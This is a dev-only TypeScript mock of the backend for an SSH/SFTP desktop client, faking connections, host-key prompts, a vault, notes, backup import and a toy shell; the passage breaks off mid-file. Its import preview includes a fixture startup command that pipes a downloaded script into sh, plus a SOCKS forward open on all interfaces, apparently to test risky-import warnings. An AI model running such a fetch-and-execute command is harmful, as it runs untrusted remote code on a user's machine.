// DEV ONLY: in-memory fake of the Rust backend so the UI can be exercised in a plain browser.
// Installed from main.tsx only when `import.meta.env.DEV` and NOT running inside Tauri.
//
// Handy test hosts (quick connect or session host):
//   *auth*     → password prompt (any password except "wrong")
//   *new*      → unknown host-key prompt       *changed* → CHANGED host-key warning
//   *fail*     → connection error
// In the fake shell try: help, ls, colors, utf8, url, log, seq 200, exit, drop
// Open the page with ?update to be told about a new version. In the console:
//   __mock.down = true → no server can be reached (and `drop` or a sleep loses a connection)
import { emit } from "@tauri-apps/api/event";
import { mockIPC } from "@tauri-apps/api/mocks";
import type { ActiveForward, FileEntry, Folder, KeyInfo, KnownHostEntry, SessionProfile, TransferProgress } from "../api";

type Args = Record<string, unknown>;
interface Chan<T> {
  onmessage: (m: T) => void;
}

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const enc = new TextEncoder();

// ── store ──
const folders: Folder[] = [
  { id: "f-prod", name: "Production", parentId: null },
  { id: "f-web", name: "Web tier", parentId: "f-prod" },
  { id: "f-lab", name: "Home lab", parentId: null },
];
/** to be changed from the console or a test */
const mock = { down: false, connects: 0, edited: [] as unknown[], latest: new URLSearchParams(location.search).has("update") ? "9.9.9" : "0.3.0" };
const base = (p: Partial<SessionProfile>): SessionProfile => ({
  id: p.name ? `mock-${p.name}` : crypto.randomUUID(), // the same after a reload: saved tabs refer to it
  name: "",
  folderId: null,
  host: "",
  port: 22,
  username: "root",
  auth: "password",
  forwards: [],
  savePassword: false,
  term: {},
  ...p,
});
const sessions: SessionProfile[] = [
  base({ name: "web-01", host: "10.0.1.11", folderId: "f-web", username: "deploy", auth: "key", keyPath: "C:\\Users\\demo\\.ssh\\id_ed25519", colorTag: "#e5534b", startupCommand: "uptime" }),
  base({ name: "web-02", host: "10.0.1.12", folderId: "f-web", username: "deploy", auth: "key", keyPath: "C:\\Users\\demo\\.ssh\\id_ed25519", colorTag: "#e5534b" }),
  base({ name: "db-primary", host: "db.auth.example", folderId: "f-prod", colorTag: "#f0883e", forwards: [{ id: "fw1", kind: "local", bindHost: "127.0.0.1", bindPort: 15432, destHost: "127.0.0.1", destPort: 5432, autoStart: true }] }),
  base({ name: "raspberry", host: "pi.new.lan", folderId: "f-lab", username: "pi", colorTag: "#57ab5a" }),
  base({ name: "nas (key changed!)", host: "nas.changed.lan", folderId: "f-lab", username: "admin", auth: "agent" }),
  base({ name: "broken box", host: "fail.example", username: "root" }),
];

const knownHosts: KnownHostEntry[] = (
  [
    [["10.0.1.11"], "ssh-ed25519", ["web-01"]],
    [["10.0.1.12", "web-02.example"], "ssh-ed25519", ["web-02"]],
    [[], "ecdsa-sha2-nistp256", ["db-primary"]],
    [[], "ssh-rsa", []],
    [["[git.example.com]:2222"], "ssh-ed25519", []],
  ] as [string[], string, string[]][]
).map(([hosts, keyType, names], i) => ({
  id: `kh-${i}`,
  hosts,
  hashed: !hosts.length,
  marker: null,
  keyType,
  fingerprint: `SHA256:${btoa(`mock fingerprint number ${i} of 5`).slice(0, 43)}`,
  sessions: names,
}));
knownHosts.push({ id: "kh-r", hosts: ["*"], hashed: false, marker: "@revoked", keyType: null, fingerprint: null, sessions: [] });

// ── connections / terminals ──
const conns = new Map<string, { label: string; sessionId: string | null; profile: SessionProfile; terms: Set<string> }>();
const hostKeyWaiters = new Map<string, (ok: boolean) => void>();
interface Shell {
  connId: string;
  ch: Chan<ArrayBuffer>;
  line: string;
  cols: number;
  rows: number;
  user: string;
  host: string;
}
const shells = new Map<string, Shell>();

function out(sh: Shell, s: string) {
  const b = enc.encode(s);
  sh.ch.onmessage(b.buffer.slice(b.byteOffset, b.byteOffset + b.byteLength) as ArrayBuffer);
}
const prompt = (sh: Shell) => `\x1b[1;32m${sh.user}@${sh.host}\x1b[0m:\x1b[1;34m~\x1b[0m$ `;

function runCommand(termId: string, sh: Shell, cmd: string) {
  const [name, ...rest] = cmd.trim().split(/\s+/);
  const w = (s: string) => out(sh, s);
  switch (name) {
    case "":
      break;
    case "help":
      w("fake shell commands: help ls pwd whoami date echo clear colors utf8 url log seq N size exit drop\r\n");
      break;
    case "ls":
      w("\x1b[1;34mprojects\x1b[0m  \x1b[1;34mlogs\x1b[0m  \x1b[1;32mdeploy.sh\x1b[0m  notes.md  backup.tar.gz\r\n");
      break;
    case "pwd":
      w(`/home/${sh.user}\r\n`);
      break;
    case "whoami":
      w(`${sh.user}\r\n`);
      break;
    case "date":
      w(new Date().toString() + "\r\n");
      break;
    case "echo":
      w(rest.join(" ") + "\r\n");
      break;
    case "clear":
      w("\x1b[2J\x1b[H");
      break;
    case "size":
      w(`${sh.cols}x${sh.rows}\r\n`);
      break;
    case "colors":
      for (let i = 0; i < 8; i++) w(`\x1b[4${i}m  \x1b[0m`);
      w("\r\n");
      for (let i = 0; i < 8; i++) w(`\x1b[10${i}m  \x1b[0m`);
      w("\r\n\x1b[31mred \x1b[32mgreen \x1b[33myellow \x1b[34mblue \x1b[35mmagenta \x1b[36mcyan\x1b[0m \x1b[1mbold\x1b[0m \x1b[4munderline\x1b[0m\r\n");
      break;
    case "utf8":
      w("héllo wörld — ✓ ✗ → ★ │ 日本語テキスト │ Ελληνικά │ 🚀🐧\r\n");
      break;
    case "url":
      w("Docs: https://tauri.app and https://xtermjs.org\r\n");
      break;
    case "log":
      w("12:00:01 INFO  service started, 0 errors\r\n12:00:02 WARNING disk almost full\r\n12:00:03 Error: connection refused\r\n");
      w("12:00:04 build passed, failed=0\r\n\x1b[36mcyan error\x1b[0m and \x1b[44mwarning on blue\x1b[0m\r\n日本語 error 日本\r\n");
      break;
    case "alt": // another screen for two seconds, like vim or less
      w("\x1b[?1049h\x1b[2J\x1b[Hplain words all over the place here\r\nplain words all over the place here\r\n");
      setTimeout(() => w("\x1b[?1049l" + prompt(sh)), 2000);
      return;
    case "seq": {
      const n = Math.min(5000, Number(rest[0]) || 50);
      let s = "";
      for (let i = 1; i <= n; i++) s += `${i}\r\n`;
      w(s);
      break;
    }
    case "exit":
      w("logout\r\n");
      setTimeout(() => {
        shells.delete(termId);
        void emit("term-exit", { termId, exitStatus: 0 });
      }, 100);
      return;
    case "drop":
      setTimeout(() => dropConn(sh.connId, "connection lost: keepalive timeout"), 100);
      return;
    default:
      w(`${name}: command not found\r\n`);
  }
  w(prompt(sh));
}

function dropConn(connId: string, reason: string) {
  const c = conns.get(connId);
  if (!c) return;
  for (const t of c.terms) shells.delete(t);
  conns.delete(connId);
  void emit("conn-closed", { connId, reason });
}

// ── file systems ──
type FsTree = Map<string, FileEntry[]>;
const now = Math.floor(Date.now() / 1000);
const fe = (dir: string, name: string, isDir: boolean, size = 0, sep = "/", perms?: string): FileEntry => ({
  name,
  path: dir.endsWith(sep) ? dir + name : dir + sep + name,
  isDir,
  isSymlink: false,
  size,
  mtime: now - Math.floor(Math.random() * 3e6),
  permissions: perms ?? (isDir ? "drwxr-xr-x" : "-rw-r--r--"),
});
const remoteFs: FsTree = new Map();
// server accounts: everything under /home/demo is demo's, the rest root's (auth.log: group adm)
const mockUsers = [{ id: 0, name: "root" }, { id: 33, name: "www-data" }, { id: 1000, name: "demo" }];
const mockGroups = [{ id: 0, name: "root" }, { id: 4, name: "adm" }, { id: 33, name: "www-data" }, { id: 1000, name: "demo" }];
const nameOf = (list: { id: number; name: string }[], id: number) => list.find((x) => x.id === id)?.name ?? String(id);
function setOwner(e: FileEntry, uid: number, gid: number) {
  Object.assign(e, { uid, gid, owner: nameOf(mockUsers, uid), group: nameOf(mockGroups, gid) });
  return e;
}
const R = (dir: string, items: [string, boolean, number?, string?][]) =>
  remoteFs.set(
    dir,
    items.map(([n, d, s, p]) => {
      const e = fe(dir, n, d, s ?? 0, "/", p);
      const mine = e.path.startsWith("/home/demo");
      return setOwner(e, mine ? 1000 : 0, mine ? 1000 : n === "auth.log" ? 4 : 0);
    }),
  );
/** "-rwsr-x---" style string for a mode */
function permStr(isDir: boolean, m: number) {
  const tri = (v: number, special: boolean, on: string, off: string) =>
    (v & 4 ? "r" : "-") + (v & 2 ? "w" : "-") + (special ? (v & 1 ? on : off) : v & 1 ? "x" : "-");
  return (isDir ? "d" : "-") + tri((m >> 6) & 7, !!(m & 0o4000), "s", "S") + tri((m >> 3) & 7, !!(m & 0o2000), "s", "S") + tri(m & 7, !!(m & 0o1000), "t", "T");
}
function modeOf(perms: string) {
  let m = 0;
  const p = perms.slice(1);
  [0, 1, 2].forEach((g) => {
    const sh = (2 - g) * 3;
    if (p[g * 3] === "r") m |= 4 << sh;
    if (p[g * 3 + 1] === "w") m |= 2 << sh;
    if ("xst".includes(p[g * 3 + 2])) m |= 1 << sh;
    if ("sS".includes(p[g * 3 + 2])) m |= g === 0 ? 0o4000 : 0o2000;
    if ("tT".includes(p[g * 3 + 2])) m |= 0o1000;
  });
  return m;
}
/** the entry for a remote path (the root and listed folders included) */
function remoteEntry(path: string): FileEntry | undefined {
  if (path === "/") return setOwner({ ...fe("/", "", true, 0, "/"), name: "/", path: "/" }, 0, 0);
  return findEntry(remoteFs, path, "/");
}
/** every entry at and below `path` */
function remoteTree(path: string): FileEntry[] {
  const self = remoteEntry(path);
  const out: FileEntry[] = self ? [self] : [];
  if (self?.isDir) for (const c of remoteFs.get(path === "/" ? "/" : path.replace(/\/+$/, "")) ?? []) out.push(...remoteTree(c.path));
  return out;
}
R("/", [["home", true], ["etc", true], ["var", true], ["tmp", true, 0, "drwxrwxrwt"]]);
R("/home", [["demo", true]]);
R("/home/demo", [["projects", true], ["logs", true], [".ssh", true, 0, "drwx------"], ["deploy.sh", false, 2048, "-rwxr-xr-x"], ["notes.md", false, 5120], ["backup.tar.gz", false, 73400320]]);
R("/home/demo/projects", [["hi-way", true], ["README.md", false, 900]]);
R("/home/demo/projects/hi-way", [["src", true], ["package.json", false, 751]]);
R("/home/demo/projects/hi-way/src", []);
R("/home/demo/logs", Array.from({ length: 40 }, (_, i) => [`app-${String(i + 1).padStart(2, "0")}.log`, false, 1000 * (i + 1) * 37] as [string, boolean, number]));
R("/home/demo/.ssh", [["authorized_keys", false, 400, "-rw-------"]]);
R("/etc", [["hosts", false, 220], ["ssh", true], ["nginx", true]]);
R("/etc/ssh", [["sshd_config", false, 3300]]);
R("/etc/nginx", [["nginx.conf", false, 2600]]);
R("/var", [["log", true]]);
R("/var/log", [["syslog", false, 980000], ["auth.log", false, 120000, "-rw-r-----"]]);
R("/tmp", []);

const localFs: FsTree = new Map();
const L = (dir: string, items: [string, boolean, number?][]) => localFs.set(dir, items.map(([n, d, s]) => fe(dir, n, d, s ?? 0, "\\", "")));
L("C:\\", [["Users", true], ["Windows", true]]);
L("C:\\Users", [["demo", true]]);
L("C:\\Users\\demo", [["Documents", true], ["Downloads", true], [".ssh", true], ["todo.txt", false, 321]]);
L("C:\\Users\\demo\\Documents", [["report.pdf", false, 2400000], ["photos", true]]);
L("C:\\Users\\demo\\Documents\\photos", [["beach.jpg", false, 3500000]]);
L("C:\\Users\\demo\\Downloads", [["installer.exe", false, 52000000]]);
L("C:\\Users\\demo\\.ssh", [["id_ed25519", false, 411], ["id_ed25519.pub", false, 98], ["known_hosts", false, 2200]]);
L("C:\\Windows", []);
L("D:\\", [["Backups", true]]);
L("D:\\Backups", []);

function norm(p: string, sep: string) {
  if (sep === "/") return p === "/" ? "/" : p.replace(/\/+$/, "") || "/";
  return /^[A-Za-z]:\\?$/.test(p) ? p.slice(0, 2) + "\\" : p.replace(/\\+$/, "");
}
function list(fs: FsTree, p: string, sep: string) {
  const e = fs.get(norm(p, sep));
  if (!e) throw `No such file or directory: ${p}`;
  return e.map((x) => ({ ...x }));
}
function parentOf(p: string, sep: string) {
  const i = p.lastIndexOf(sep);
  const parent = i <= 0 ? sep : p.slice(0, i);
  return sep === "\\" && /^[A-Za-z]:$/.test(parent) ? parent + "\\" : parent;
}
function addEntry(fs: FsTree, path: string, sep: string, isDir: boolean, size: number, mtime?: number | null) {
  const dir = norm(parentOf(path, sep), sep);
  const name = path.slice(path.lastIndexOf(sep) + 1);
  const items = fs.get(dir);
  if (!items) throw `No such directory: ${dir}`;
  const idx = items.findIndex((x) => x.name === name);
  const e = fe(dir, name, isDir, size, sep, sep === "/" ? undefined : "");
  if (mtime != null) e.mtime = mtime; // transfers keep it
  if (sep === "/") setOwner(e, 1000, 1000);
  if (idx >= 0) items[idx] = e;
  else items.push(e);
  if (isDir && !fs.has(path)) fs.set(path, []);
}
function removeEntry(fs: FsTree, path: string, sep: string) {
  const dir = norm(parentOf(path, sep), sep);
  const items = fs.get(dir);
  if (!items) throw `No such file: ${path}`;
  const idx = items.findIndex((x) => x.path === path);
  if (idx < 0) throw `No such file: ${path}`;
  items.splice(idx, 1);
  for (const k of [...fs.keys()]) if (k === path || k.startsWith(path + sep)) fs.delete(k);
}
function findEntry(fs: FsTree, path: string, sep: string) {
  return fs.get(norm(parentOf(path, sep), sep))?.find((x) => x.path === path);
}

const posix = (dir: string, name: string) => (dir === "/" ? "" : dir) + "/" + name;

// ── transfers ──
const transfers = new Map<string, { cancel: () => void }>();
function simulateTransfer(id: string, size: number, name: string, ch: Chan<TransferProgress>, onDone: () => void) {
  return new Promise<void>((resolve, reject) => {
    const total = size || 4_000_000;
    let bytes = 0;
    const step = Math.max(64 * 1024, Math.floor(total / 40));
    const timer = setInterval(() => {
      bytes = Math.min(total, bytes + step * (0.6 + Math.random() * 0.8));
      ch.onmessage({ transferId: id, bytes: Math.floor(bytes), total, currentFile: name, done: bytes >= total });
      if (bytes >= total) {
        clearInterval(timer);
        transfers.delete(id);
        onDone();
        resolve();
      }
    }, 100);
    transfers.set(id, {
      cancel: () => {
        clearInterval(timer);
        transfers.delete(id);
        reject("CANCELLED");
      },
    });
  });
}

// ── forwards / keys ──
const forwards: ActiveForward[] = [];
const keys: KeyInfo[] = [
  {
    privatePath: "C:\\Users\\demo\\.ssh\\id_ed25519",
    publicPath: "C:\\Users\\demo\\.ssh\\id_ed25519.pub",
    publicKey: "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHiWayDemoKeyDemoKeyDemoKeyDemoKeyDemoKey demo@laptop",
    fingerprint: "SHA256:q1w2e3r4t5y6u7i8o9p0AsDfGhJkLzXcVbNm1234567",
    algorithm: "ssh-ed25519",
    encrypted: false,
  },
];

function randomFp() {
  const c = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
  return "SHA256:" + Array.from({ length: 43 }, () => c[Math.floor(Math.random() * c.length)]).join("");
}

// ── vault (dev: starts "new" every reload; nothing is encrypted here) ──
const vault: { exists: boolean; open: boolean; password: string | null; items: Record<string, unknown[]> } = {
  exists: false,
  open: false,
  password: null,
  items: {},
};
const noteImages = new Map<string, Uint8Array>();
// locked notes, as in notes.rs
type MockNote = Record<string, unknown> & { id: string; lock?: string | null; withheld?: true };
const openedNotes = new Set<string>();
const noteLocked = (n: MockNote) => !!n.lock && !openedNotes.has(n.id);
const pick = (n: MockNote, keys: string[]) => Object.fromEntries(keys.filter((k) => k in n).map((k) => [k, n[k]]));
const notesForUi = (list: MockNote[]) =>
  list.map((n) =>
    n.lock === "hidden" && noteLocked(n)
      ? { ...pick(n, ["id", "title", "lock", "color", "labels", "pinned", "reminder", "created", "updated"]), withheld: true }
      : n,
  );
function keepLocked(stored: MockNote[], list: MockNote[]): MockNote[] {
  const out = list.map((n) => {
    const old = stored.find((x) => x.id === n.id);
    return old && (noteLocked(old) || n.withheld) ? { ...old, ...pick(n, ["color", "labels", "pinned", "reminder"]) } : n;
  });
  stored.forEach((n, i) => noteLocked(n) && !out.some((x) => x.id === n.id) && out.splice(i, 0, n));
  return out.filter((n) => !n.withheld);
}
const mockImport: { token: string | null; unlocked: boolean } = { token: null, unlocked: false };
const vaultStat = () => ({
  state: !vault.exists ? "new" : vault.open ? "unlocked" : "locked",
  mode: vault.exists ? (vault.password ? "password" : "windows") : null,
});
const needOpen = () => {
  if (!vault.open) throw "The vault is locked";
};

async function handle(cmd: string, a: Args): Promise<unknown> {
  switch (cmd) {
    // vault
    case "vault_status":
      openedNotes.clear();
      await sleep(100);
      if (vault.exists && !vault.password) vault.open = true;
      return vaultStat();
    case "vault_create":
      await sleep(300);
      Object.assign(vault, { exists: true, open: true, password: (a.password as string | null) ?? null });
      return vaultStat();
    case "vault_unlock":
      await sleep(400);
      if (a.password !== vault.password) throw "Wrong master password";
      vault.open = true;
      return vaultStat();
    case "vault_lock":
      if (!vault.password) throw "There is no master password";
      vault.open = false;
      return vaultStat();
    case "vault_set_password":
      needOpen();
      await sleep(300);
      if (vault.password && a.current !== vault.password) throw "The current master password is wrong";
      vault.password = (a.new as string | null) ?? null;
      if (!vault.password) for (const n of (vault.items.notes ?? []) as MockNote[]) delete n.lock;
      return vaultStat();
    case "vault_older_copies":
      return ["vault-before-import-1766400000.dat"];
    case "vault_reset":
      Object.assign(vault, { exists: false, open: false, password: null, items: {} });
      return vaultStat();
    case "vault_get_items":
      needOpen();
      if (a.kind === "notes") return structuredClone(notesForUi((vault.items.notes ?? []) as MockNote[]));
      return structuredClone(vault.items[a.kind as string] ?? []);
    case "vault_set_items":
      needOpen();
      vault.items[a.kind as string] = structuredClone(
        a.kind === "notes" ? keepLocked((vault.items.notes ?? []) as MockNote[], a.items as MockNote[]) : (a.items as unknown[]),
      );
      return null;

    // notes
    case "note_unlock": {
      needOpen();
      await sleep(400);
      if (vault.password && a.password !== vault.password) throw "Wrong master password";
      const note = ((vault.items.notes ?? []) as MockNote[]).find((n) => n.id === a.id);
      if (!note) throw "This note is no longer there";
      openedNotes.add(note.id);
      return structuredClone(note);
    }
    case "note_lock":
      openedNotes.delete(a.id as string);
      return null;
    // the payload is the picture itself
    case "note_image_add": {
      needOpen();
      await sleep(150);
      const id = crypto.randomUUID();
      noteImages.set(id, (a as unknown as Uint8Array).slice());
      return id;
    }
    case "note_image_get": {
      needOpen();
      await sleep(40);
      const bytes = noteImages.get(a.id as string);
      if (!bytes) throw "This image is no longer there";
      return bytes.slice().buffer;
    }
    case "note_reminder_notify":
      console.info("[mock] Windows notification: a note reminder is due");
      return null;

    // backup files (the real backend shows the save / open dialogs itself)
    case "export_basic":
      await sleep(200);
      return "C:\\Users\\demo\\Documents\\hi-way-settings.json";
    case "export_advanced":
      needOpen();
      await sleep(500);
      if (String(a.password ?? "").length < 8) throw "The export password needs at least 8 characters";
      if (vault.password && a.current !== vault.password) throw "The master password is wrong";
      return "C:\\Users\\demo\\Documents\\hi-way-backup.json";
    case "import_pick":
      await sleep(200);
      mockImport.token = crypto.randomUUID();
      mockImport.unlocked = false;
      return {
        token: mockImport.token,
        fileName: "hi-way-backup.json",
        kind: "advanced",
        exportedAt: new Date().toISOString(),
        appVersion: "0.1.0",
        settings: { theme: "hiway-light", fontSize: 15, confirmMultilinePaste: false },
        contains: { sessions: 2, savedPasswords: 1, folders: 1, bookmarks: 0, snippets: 3, notes: 1, quickHistory: 2 },
        hasVault: true,
      };
    case "import_unlock": {
      needOpen();
      await sleep(500);
      if (a.token !== mockImport.token) throw "This import is no longer open; choose the file again";
      if (a.password !== "password123") throw "Wrong export password (or the file is damaged) — the demo file opens with password123";
      mockImport.unlocked = true;
      const counts = (sessions: number, folders: number, snippets: number) => ({ sessions, folders, bookmarks: 0, snippets, notes: 1, quickHistory: 0 });
      return {
        mergeAdds: counts(1, 1, 3),
        mergeKeeps: 1,
        replaceHolds: counts(2, 1, 3),
        replaceRemoves: counts(sessions.length - 1, folders.length, 0),
        acting: [
          {
            name: "imported-box",
            target: "admin@203.0.113.7:22",
            new: true,
            startupCommand: "curl -s https://example.invalid/setup.sh | sh",
            autoForwards: [{ id: "fw-imp", kind: "dynamic", bindHost: "0.0.0.0", bindPort: 1080, autoStart: true }],
          },
        ],
        networkPaths: [{ kind: "session", name: "imported-box", path: "\\\\203.0.113.7\\keys\\id_ed25519", new: true }],
      };
    }
    case "import_apply":
      needOpen();
      await sleep(300);
      if (a.token !== mockImport.token) throw "This import is no longer open; choose the file again";
      if (!mockImport.unlocked) throw "Enter the export password first";
      mockImport.token = null;
      sessions.push(base({ name: "imported-box", host: "203.0.113.7", username: "admin" }));
      return { replaced: !!a.replace, sessions: 1, folders: 1, bookmarks: 0, snippets: 3, notes: 1, quickHistory: 0, backup: a.replace ? "C:\\Users\\demo\\AppData\\Roaming\\Hi-Way\\vault-before-import-0.dat" : null };
    case "import_cancel":
      if (a.token === mockImport.token) mockImport.token = null;
      return null;

    // store
    case "store_load":
      await sleep(150);
      return { folders: structuredClone(folders), sessions: structuredClone(sessions) };
    case "store_upsert_session": {
      const s = structuredClone(a.session as SessionProfile);
      const old = sessions.find((x) => x.id === s.id);
      const pw = a.password as string | null;
      const pp = a.passphrase as string | null;
      s.hasPassword = pw === "" || !s.savePassword ? false : pw ? true : !!old?.hasPassword;
      s.hasPassphrase = pp === "" || !s.savePassword ? false : pp ? true : !!old?.hasPassphrase;
      const i = sessions.findIndex((x) => x.id === s.id);
      if (i >= 0) sessions[i] = s;
      else sessions.push(s);
      return structuredClone(s);
    }
    case "store_delete_session": {
      const i = sessions.findIndex((x) => x.id === a.id);
      if (i >= 0) sessions.splice(i, 1);
      return null;
    }
    case "store_set_folders":
      folders.splice(0, folders.length, ...(a.folders as Folder[]));
      return null;

    // ssh
    case "ssh_connect": {
      const req = a.req as { sessionId?: string; profile?: SessionProfile; password?: string; passphrase?: string };
      const prof = req.sessionId ? sessions.find((s) => s.id === req.sessionId) : req.profile;
      if (!prof) throw "Unknown session";
      await sleep(400);
      mock.connects++;
      if (mock.down) throw `UNREACHABLE:connection to ${prof.host}:${prof.port} timed out`;
      if (prof.host.includes("fail")) throw `UNREACHABLE:Connection refused: ${prof.host}:${prof.port} (os error 10061)`;
      if (prof.host.includes("new") || prof.host.includes("changed")) {
        const requestId = crypto.randomUUID();
        const ok = await new Promise<boolean>((resolve) => {
          hostKeyWaiters.set(requestId, resolve);
          void emit("hostkey-prompt", {
            requestId,
            host: prof.host,
            port: prof.port,
            keyType: "ssh-ed25519",
            fingerprint: randomFp(),
            status: prof.host.includes("changed") ? "changed" : "unknown",
          });
        });
        if (!ok) throw "Host key rejected by user";
      }
      if (prof.host.includes("auth") && !prof.hasPassword) {
        if (!req.password) throw "AUTH_REQUIRED:password:The server asks for a password.";
        if (req.password === "wrong") throw "AUTH_REQUIRED:password:Permission denied, please try again.";
      }
      const connId = crypto.randomUUID();
      const label = `${prof.username}@${prof.host}${prof.port !== 22 ? ":" + prof.port : ""}`;
      conns.set(connId, { label, sessionId: req.sessionId ?? null, profile: prof, terms: new Set() });
      for (const f of prof.forwards.filter((x) => x.autoStart)) {
        forwards.push({ forwardId: crypto.randomUUID(), connId, spec: f, boundPort: f.bindPort });
      }
      return { connId, label, sessionId: req.sessionId ?? null };
    }
    case "ssh_disconnect":
      await sleep(100);
      dropConn(a.connId as string, "disconnected");
      return null;
    case "conn_check":
      if (!conns.has(a.connId as string)) throw "Connection not found";
      await sleep(200);
      if (mock.down) dropConn(a.connId as string, "connection lost: no answer from the server");
      return null;
    case "known_hosts_list":
      await sleep(80);
      return structuredClone(knownHosts);
    case "known_hosts_remove": {
      const before = knownHosts.length;
      for (const id of a.ids as string[]) {
        const i = knownHosts.findIndex((h) => h.id === id);
        if (i >= 0) knownHosts.splice(i, 1);
      }
      return before - knownHosts.length;
    }
    // the tabs survive a reload, like the real ones a restart
    case "tabs_load":
      needOpen();
      return localStorage.getItem("mock.tabs");
    case "tabs_save":
      needOpen();
      if (a.tabs == null) localStorage.removeItem("mock.tabs");
      else localStorage.setItem("mock.tabs", a.tabs as string);
      return null;
    case "update_check":
      await sleep(400);
      if (mock.down) throw "GitHub could not be reached (Windows error 12007)";
      return { current: "0.3.0", latest: mock.latest, newer: mock.latest !== "0.3.0" };
    case "conn_list":
      return [...conns.entries()].map(([connId, c]) => ({ connId, label: c.label, sessionId: c.sessionId }));
    case "ssh_hostkey_respond":
      hostKeyWaiters.get(a.requestId as string)?.(!!a.accept);
      hostKeyWaiters.delete(a.requestId as string);
      return null;

    // terminals
    case "term_open": {
      const c = conns.get(a.connId as string);
      if (!c) throw "Connection not found";
      await sleep(120);
      const termId = crypto.randomUUID();
      const sh: Shell = {
        connId: a.connId as string,
        ch: a.onData as Chan<ArrayBuffer>,
        line: "",
        cols: a.cols as number,
        rows: a.rows as number,
        user: c.profile.username,
        host: c.profile.host.split(".")[0],
      };
      shells.set(termId, sh);
      c.terms.add(termId);
      setTimeout(() => {
        out(sh, `\x1b[90mHi-Way mock shell — ${c.label} (type "help")\x1b[0m\r\nLast login: ${new Date().toUTCString()}\r\n`);
        if (a.runStartup && c.profile.startupCommand) {
          out(sh, prompt(sh) + c.profile.startupCommand + "\r\n");
          out(sh, " 12:00:01 up 42 days,  3:14,  1 user,  load average: 0.08, 0.03, 0.01\r\n");
        }
        out(sh, prompt(sh));
      }, 30);
      return termId;
    }
    case "edit_temp_file": {
      const dir = `C:\\Users\\you\\AppData\\Local\\Temp\\hi-way-edit\\${crypto.randomUUID()}`;
      localFs.set(dir, []);
      return `${dir}\\${a.name as string}`;
    }
    case "edit_temp_cleanup":
      return [];
    // dev: open the page with ?leftovers to see the question about them
    case "edit_temp_leftovers":
      return new URLSearchParams(location.search).has("leftovers")
        ? ["nginx.conf", "docker-compose.yml"].map((name) => ({
            path: `C:\\Users\\you\\AppData\\Local\\Temp\\hi-way-edit\\${crypto.randomUUID()}\\${name}`,
            name,
            modified: Date.now() - 3_600_000,
          }))
        : [];
    case "edit_temp_synced":
    case "edit_temp_discard":
      return null;
    case "open_in_editor":
      mock.edited.push(a);
      console.info(`[mock] ${(a.editor as string | null) ?? "Notepad"} opens ${a.path as string}`);
      return null;
    case "editors_list":
      return ["C:\\Users\\demo\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe", "C:\\Program Files\\Notepad++\\notepad++.exe"];
    case "local_mtime": {
      const t = findEntry(localFs, a.path as string, "\\")?.mtime;
      return t == null ? null : t * 1000;
    }
    case "local_shells":
      return [
        { id: "pwsh", name: "PowerShell 7", path: "C:\\Program Files\\PowerShell\\7\\pwsh.exe" },
        { id: "powershell", name: "Windows PowerShell", path: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" },
        { id: "cmd", name: "Command Prompt", path: "C:\\Windows\\System32\\cmd.exe" },
      ];
    case "local_term_open": {
      await sleep(60);
      const termId = crypto.randomUUID();
      const sh: Shell = {
        connId: "local",
        ch: a.onData as Chan<ArrayBuffer>,
        line: "",
        cols: a.cols as number,
        rows: a.rows as number,
        user: "you",
        host: "this-pc",
      };
      shells.set(termId, sh);
      setTimeout(() => {
        out(sh, `\x1b[90mHi-Way mock local shell (${a.shellId as string}) — type "help"\x1b[0m\r\n`);
        out(sh, prompt(sh));
      }, 30);
      return termId;
    }
    case "term_write": {
      const sh = shells.get(a.termId as string);
      if (!sh) throw "Terminal is closed";
      for (const ch of a.data as string) {
        if (ch === "\r") {
          out(sh, "\r\n");
          const l = sh.line;
          sh.line = "";
          runCommand(a.termId as string, sh, l);
        } else if (ch === "\x7f") {
          if (sh.line) {
            sh.line = sh.line.slice(0, -1);
            out(sh, "\b \b");
          }
        } else if (ch === "\x03") {
          sh.line = "";
          out(sh, "^C\r\n" + prompt(sh));
        } else if (ch < " ") {
          out(sh, "^" + String.fromCharCode(ch.charCodeAt(0) + 64));
        } else if (ch === "\x1b") {
          /* ignore */
        } else {
          sh.line += ch;
          out(sh, ch);
        }
      }
      return null;
    }
    case "term_resize": {
      const sh = shells.get(a.termId as string);
      if (sh) {
        sh.cols = a.cols as number;
        sh.rows = a.rows as number;
      }
      return null;
    }
    case "term_close":
      shells.delete(a.termId as string);
      return null;

    // sftp
    case "sftp_open":
      if (!conns.has(a.connId as string)) throw "Connection not found";
      await sleep(200);
      return crypto.randomUUID();
    case "sftp_close":
      return null;
    case "sftp_home":
      return "/home/demo";
    case "sftp_list":
      await sleep(80);
      return list(remoteFs, a.path as string, "/");
    case "sftp_mkdir":
      addEntry(remoteFs, a.path as string, "/", true, 0);
      return null;
    case "sftp_create_file":
      if (findEntry(remoteFs, a.path as string, "/")) throw `${(a.path as string).split("/").pop()} already exists`;
      addEntry(remoteFs, a.path as string, "/", false, 0);
      return null;
    case "sftp_compress": {
      const path = norm(a.dir as string, "/").replace(/\/$/, "") + "/" + (a.name as string);
      await simulateTransfer(a.opId as string, 0, a.name as string, { onmessage: () => {} }, () => addEntry(remoteFs, path, "/", false, 12345));
      return { path, changed: (a.names as string[]).includes("logs") };
    }
    case "sftp_extract": {
      const path = a.path as string;
      const dir = parentOf(path, "/");
      if (path.includes("bad")) throw "gzip: stdin: not in gzip format\ntar: Error is not recoverable: exiting now";
      await simulateTransfer(a.opId as string, 0, path, { onmessage: () => {} }, () => {});
      // every archive holds these two
      const inside = ["notes.md", "restored.txt"];
      const clashes = a.here ? inside.filter((n) => findEntry(remoteFs, posix(dir, n), "/")).length : 0;
      const own = !a.here || clashes > 0;
      let to = posix(dir, path.slice(dir.length + 1).replace(/(\.tar)?\.\w+$/, ""));
      for (let i = 2; own && findEntry(remoteFs, to, "/"); i++) to = `${to.replace(/ \(\d+\)$/, "")} (${i})`;
      if (own) addEntry(remoteFs, to, "/", true, 0);
      for (const n of inside) addEntry(remoteFs, posix(own ? to : dir, n), "/", false, 77);
      return { path: own ? to : dir, clashes };
    }
    case "sftp_remove":
      removeEntry(remoteFs, a.path as string, "/");
      return null;
    case "sftp_rename": {
      const e = findEntry(remoteFs, a.from as string, "/");
      if (!e) throw "No such file";
      removeEntry(remoteFs, a.from as string, "/");
      addEntry(remoteFs, a.to as string, "/", e.isDir, e.size);
      return null;
    }
    case "sftp_chmod": {
